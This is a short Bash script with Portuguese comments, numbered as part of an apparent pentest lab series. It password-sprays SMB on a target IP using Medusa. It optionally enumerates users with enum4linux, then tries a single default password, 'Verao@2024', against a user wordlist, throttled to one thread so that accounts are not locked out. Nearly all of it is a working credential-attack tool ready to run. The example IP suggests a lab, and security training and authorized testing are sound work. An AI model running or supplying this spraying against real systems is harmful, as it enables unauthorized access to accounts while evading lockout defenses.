#!/usr/bin/env bash
# =====================================================================
# 03-spray-smb.sh  -  Password spraying em SMB com Medusa
# Uso: ./03-spray-smb.sh <IP_ALVO> [SENHA]
# UMA senha contra MUITOS usuarios (reduz risco de lockout).
# Rode novamente trocando a senha para "espalhar" mais algumas.
# =====================================================================
set -euo pipefail
ALVO="${1:?Informe o IP do alvo. Ex.: ./03-spray-smb.sh 192.168.56.20}"
SENHA="${2:-Verao@2024}"
WL="$(dirname "$0")/../wordlists"

echo "[*] (Opcional) Enumerando usuarios SMB..."
command -v enum4linux >/dev/null && enum4linux -U "$ALVO" || echo "    enum4linux nao encontrado; use nmap --script smb-enum-users"

echo "[*] Spraying da senha '${SENHA}' contra usuarios de usuarios-smb.txt..."
medusa -h "$ALVO" \
       -U "$WL/usuarios-smb.txt" \
       -p "$SENHA" \
       -M smbnt \
       -t 1 -v 4
